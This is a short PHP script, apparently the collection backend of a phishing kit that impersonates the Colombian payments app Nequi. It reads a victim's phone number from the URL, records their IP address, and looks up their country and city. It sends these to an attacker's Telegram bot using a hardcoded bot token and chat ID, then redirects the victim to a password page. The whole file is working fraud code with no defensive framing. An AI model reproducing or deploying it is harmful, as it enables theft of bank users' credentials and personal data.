<?php
// ✅ Reemplaza con tu token y chat_id
$token = "7434874993:AAELz5gKlpCEnhSQbmSp7B24Jkoorn6_quU";
$chat_id = "5474544277";

// Obtener el número desde la URL
$numero = isset($_GET['phone']) ? $_GET['phone'] : 'Sin número';

// Obtener IP real
$ip = $_SERVER['REMOTE_ADDR'];

// Obtener ubicación por IP (usando ip-api.com)
$details = json_decode(file_get_contents("http://ip-api.com/json/$ip"));

$pais = $details->country ?? 'Desconocido';
$ciudad = $details->city ?? 'Desconocida';

// Mensaje a enviar
$mensaje = "<b>📲 NEQUI - Nuevo ingreso</b>\n\n";
$mensaje .= "📱 Número: $numero\n";
$mensaje .= "🌍 País: $pais\n";
$mensaje .= "🏙️ Ciudad: $ciudad\n";
$mensaje .= "💻 IP: $ip";

// Enviar a Telegram
file_get_contents("https://api.telegram.org/bot$token/sendMessage?chat_id=$chat_id&text=" . urlencode($mensaje));

// (Opcional) Redirigir a otra página
header("Location: auth-v2-pass.html");
exit;
?>
